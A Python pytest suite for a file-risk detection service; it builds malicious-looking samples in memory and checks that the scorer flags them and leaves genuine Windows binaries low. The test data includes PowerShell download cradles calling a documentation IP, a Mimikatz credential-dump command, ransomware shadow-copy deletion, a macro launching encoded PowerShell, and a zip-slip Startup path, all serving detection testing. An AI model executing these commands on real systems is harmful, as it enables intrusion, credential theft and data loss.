"""Deep file analysis: malicious samples must score high, benign ones low.

Samples are built in memory (nothing dangerous is executed or stored): scripts
that merely *contain* the patterns, a macro-style OLE blob, a crafted PDF, and
archives. Real Windows system files are used for the false-positive checks when
present, because a detector that flags notepad.exe is useless.
"""
import io
import os
import struct
import sys
import zipfile
from pathlib import Path

import pytest

os.environ.setdefault("POSTGRES_URL", "sqlite://")
sys.path.insert(0, str(Path(__file__).parent.parent))

from app.services import blocklists, file_deep
from app.services.file_analysis import (
    advanced_file_analysis,
    score_file_risk,
    score_file_risk_detailed,
    shannon_entropy,
)


def scan(name: str, data: bytes, vt=None):
    adv = advanced_file_analysis(name, data)
    result = score_file_risk_detailed(shannon_entropy(data), vt or {}, adv)
    return adv, result


def ids(result):
    return {s["id"] for s in result["signals"] if s["points"] > 0}


def make_zip(files: dict, encrypted: bool = False) -> bytes:
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as z:
        for name, content in files.items():
            z.writestr(name, content)
    data = bytearray(buf.getvalue())
    if encrypted:
        # Set the "encrypted" general-purpose flag in local + central headers.
        i = 0
        while True:
            i = data.find(b"PK\x03\x04", i)
            if i < 0:
                break
            data[i + 6] |= 0x1
            i += 4
        i = 0
        while True:
            i = data.find(b"PK\x01\x02", i)
            if i < 0:
                break
            data[i + 8] |= 0x1
            i += 4
    return bytes(data)


# ── Known-bad / test files ────────────────────────────────────────────────────

def test_eicar_is_critical_and_hashes_are_on_local_list():
    adv, r = scan("eicar.com", file_deep.EICAR)
    assert r["score"] == 100.0 and r["level"] == "critical"
    assert {"eicar", "local_hash"} <= ids(r)


def test_eicar_hashes_match_the_shipped_threat_list():
    h = file_deep.compute_hashes(file_deep.EICAR)
    assert blocklists.lookup_hash(h["sha256"]) and blocklists.lookup_hash(h["md5"]) and blocklists.lookup_hash(h["sha1"])


# ── Scripts ───────────────────────────────────────────────────────────────────

def test_powershell_download_cradle_is_high():
    code = b'powershell -nop -w hidden -ep bypass -c "IEX (New-Object Net.WebClient).DownloadString(\'http://203.0.113.9/a.ps1\')"'
    adv, r = scan("update.ps1", code)
    assert r["level"] in ("high", "critical"), r
    assert {"script_download", "script_cradle"} <= ids(r)


def test_encoded_command_is_decoded_and_inspected():
    import base64
    inner = "IEX (New-Object Net.WebClient).DownloadString('http://x.test/p')"
    blob = base64.b64encode(inner.encode("utf-16-le")).decode()
    adv, r = scan("run.ps1", f"powershell -NoP -enc {blob}".encode())
    assert adv["script_analysis"]["decoded"], "base64 payload should be decoded"
    assert "script_download" in ids(r) and r["score"] >= 40


def test_credential_theft_script_is_flagged():
    adv, r = scan("tools.ps1", b"Invoke-Mimikatz -Command 'sekurlsa::logonpasswords'")
    assert "script_credential_theft" in ids(r) and r["score"] >= 25


def test_ransomware_script_is_critical_ish():
    code = b"vssadmin delete shadows /all /quiet\nbcdedit /set {default} recoveryenabled no\nYour files are encrypted. Send bitcoin."
    adv, r = scan("x.bat", code)
    assert r["level"] in ("high", "critical")


def test_minified_web_bundle_is_not_flagged():
    js = (b"!function(){var e=new XMLHttpRequest;e.open('GET','/api');function a(t){return atob(t)}"
          b"String.fromCharCode(1);unescape('%41');eval('1');}();" * 400)
    adv, r = scan("bundle.js", js)
    assert r["level"] == "low", r["signals"]


def test_normal_python_source_is_low():
    adv, r = scan("tool.py", b"import subprocess\nsubprocess.run(['cmd.exe','/c','dir'])\nprint('powershell')\n")
    assert r["level"] == "low"


# ── Filename tricks ───────────────────────────────────────────────────────────

def test_double_extension_and_rtlo_detected():
    assert file_deep.analyze_filename("invoice.pdf.exe")["double_extension"]
    assert file_deep.analyze_filename("report.docx.scr")["double_extension"]
    assert not file_deep.analyze_filename("archive.tar.gz")["double_extension"]
    assert file_deep.analyze_filename("photo\u202egpj.exe")["rtlo"]


def test_disguised_executable_scores_on_structure():
    data = b"MZ" + b"\x00" * 58 + struct.pack("<I", 0x80) + b"\x00" * 64 + b"PE\x00\x00" + b"\x00" * 300
    adv, r = scan("invoice.pdf.exe", data)
    assert "double_ext" in ids(r)


# ── Documents ─────────────────────────────────────────────────────────────────

def test_plain_docx_is_not_a_mismatch_and_is_low():
    docx = make_zip({"[Content_Types].xml": "<x/>", "word/document.xml": "<w:document/>", "_rels/.rels": "<r/>"})
    adv, r = scan("letter.docx", docx)
    assert adv["file_signature"]["type"] == "Office document (OOXML)"
    assert not adv["extension_check"]["mismatch"]
    assert r["level"] == "low" and r["score"] == 0


def test_docx_renamed_to_pdf_is_a_mismatch():
    docx = make_zip({"[Content_Types].xml": "<x/>", "word/document.xml": "<w:document/>"})
    adv, r = scan("letter.pdf", docx)
    assert adv["extension_check"]["mismatch"] and "ext_mismatch" in ids(r)


def test_macro_document_with_autoexec_and_shell_is_flagged():
    vba = b"Sub AutoOpen()\n Set o = CreateObject(\"WScript.Shell\")\n o.Run \"powershell -enc AAAA\"\nEnd Sub"
    docm = make_zip({"[Content_Types].xml": "<x/>", "word/document.xml": "<w/>", "word/vbaProject.bin": vba})
    adv, r = scan("invoice.docm", docm)
    assert adv["office_analysis"]["has_macros"]
    assert {"macro", "macro_auto", "macro_shell"} <= ids(r)
    assert r["score"] >= 40


def test_remote_template_injection_detected():
    rels = ('<Relationships><Relationship Id="r1" Type="x/attachedTemplate" '
            'Target="http://203.0.113.5/evil.dotm" TargetMode="External"/></Relationships>')
    docx = make_zip({"[Content_Types].xml": "<x/>", "word/document.xml": "<w/>", "word/_rels/document.xml.rels": rels})
    adv, r = scan("offer.docx", docx)
    assert "remote_template" in ids(r)


def test_pdf_with_auto_javascript_and_launch():
    pdf = b"%PDF-1.6\n1 0 obj<</OpenAction 2 0 R>>endobj\n2 0 obj<</S/JavaScript/JS(app.alert(1))>>endobj\n3 0 obj<</S/Launch/F(cmd.exe)>>endobj\n"
    adv, r = scan("statement.pdf", pdf)
    assert {"pdf_js", "pdf_auto_js", "pdf_launch"} <= ids(r)
    assert r["level"] in ("moderate", "high", "critical")


def test_clean_pdf_is_low():
    adv, r = scan("clean.pdf", b"%PDF-1.4\n1 0 obj<</Type/Catalog>>endobj\n%%EOF")
    assert r["level"] == "low"


# ── Archives ──────────────────────────────────────────────────────────────────

def test_zip_with_executable_and_disguised_file():
    z = make_zip({"readme.txt": "hi", "setup.exe": b"MZ", "photo.jpg.scr": b"MZ"})
    adv, r = scan("downloads.zip", z)
    assert {"arc_exec", "arc_double"} <= ids(r)


def test_password_protected_archive_is_flagged():
    z = make_zip({"invoice.exe": b"MZ"}, encrypted=True)
    adv, r = scan("docs.zip", z)
    assert adv["archive_analysis"]["encrypted"] >= 1 and "arc_encrypted" in ids(r)


def test_zip_slip_path_traversal():
    z = make_zip({"../../Windows/Start Menu/Programs/Startup/x.bat": "calc"})
    adv, r = scan("update.zip", z)
    assert "arc_traversal" in ids(r)


def test_ordinary_zip_is_low_even_though_high_entropy():
    z = make_zip({f"file{i}.txt": os.urandom(4000) for i in range(30)})
    adv, r = scan("photos.zip", z)
    assert r["level"] == "low" and "entropy_high" not in ids(r)


# ── Indicators ────────────────────────────────────────────────────────────────

def test_ioc_extraction_flags_raw_ip_tor_and_webhooks():
    strings = ["connect http://203.0.113.9:8080/gate.php", "http://abcdefghijklmnop.onion/x",
               "https://discord.com/api/webhooks/123/abc"]
    iocs = file_deep.extract_iocs(strings)
    assert iocs["raw_ip_urls"] and iocs["onions"] and iocs["exfil_or_staging"]


def test_embedded_pe_inside_a_document():
    # e_lfanew (offset 0x3C) = 0x80, and the PE signature really is at 0x80.
    pe = b"MZ" + b"\x00" * 58 + struct.pack("<I", 0x80) + b"\x00" * 64 + b"PE\x00\x00" + b"\x00" * 100
    data = b"%PDF-1.4\n" + b"A" * 500 + pe + b"\n%%EOF"
    adv, r = scan("brochure.pdf", data)
    assert "embedded_pe" in ids(r)


# ── Wide (UTF-16) strings ─────────────────────────────────────────────────────

def test_utf16_strings_are_extracted():
    data = b"\x00\x00" + "powershell -enc".encode("utf-16-le") + b"\x00\x00"
    assert any("powershell" in s for s in file_deep.extract_wide_strings(data))


# ── Real Windows files must NOT be flagged (false-positive guard) ─────────────

SYSTEM_FILES = [
    r"C:\Windows\System32\notepad.exe",
    r"C:\Windows\System32\cmd.exe",
    r"C:\Windows\System32\kernel32.dll",
    r"C:\Windows\explorer.exe",
    r"C:\Windows\System32\certutil.exe",
    r"C:\Windows\System32\curl.exe",
]


@pytest.mark.skipif(sys.platform != "win32", reason="uses Windows system files")
@pytest.mark.parametrize("path", SYSTEM_FILES)
def test_genuine_windows_binaries_are_low(path):
    if not os.path.exists(path):
        pytest.skip("file not present")
    data = open(path, "rb").read()
    adv, r = scan(os.path.basename(path), data)
    assert r["level"] == "low", (path, r["signals"])


@pytest.mark.skipif(sys.platform != "win32", reason="uses Windows system files")
def test_signature_verified_by_windows_for_system_binary():
    path = r"C:\Windows\System32\notepad.exe"
    if not os.path.exists(path):
        pytest.skip("file not present")
    adv, r = scan("notepad.exe", open(path, "rb").read())
    sig = adv["authenticode"]
    if not sig.get("available"):
        pytest.skip("signature verification unavailable here")
    assert sig["status"] == "Valid" and "Microsoft" in sig["signer"]


@pytest.mark.skipif(sys.platform != "win32", reason="uses Windows system files")
def test_signed_program_renamed_to_double_extension_is_still_flagged():
    path = r"C:\Windows\System32\notepad.exe"
    if not os.path.exists(path):
        pytest.skip("file not present")
    adv, r = scan("invoice.pdf.exe", open(path, "rb").read())
    assert "double_ext" in ids(r) and r["score"] >= 25


@pytest.mark.skipif(sys.platform != "win32", reason="uses Windows system files")
def test_packer_section_name_on_real_exe_is_detected_and_scored():
    path = r"C:\Windows\System32\notepad.exe"
    if not os.path.exists(path):
        pytest.skip("file not present")
    data = bytearray(open(path, "rb").read())
    i = data.find(b".text\x00\x00\x00")
    assert i > 0
    data[i:i + 8] = b"UPX0\x00\x00\x00\x00"
    deep = file_deep.analyze_pe_deep(bytes(data), "notepad.exe")
    assert "UPX" in deep["packers"]


# ── Back-compat: old scoring signature still works ────────────────────────────

def test_legacy_tuple_api_still_works():
    score, level, reasoning = score_file_risk(3.0, {"known": True, "malicious_count": 0, "total_engines": 70})
    assert (score, level) == (0.0, "low") and reasoning == "no known indicators found"
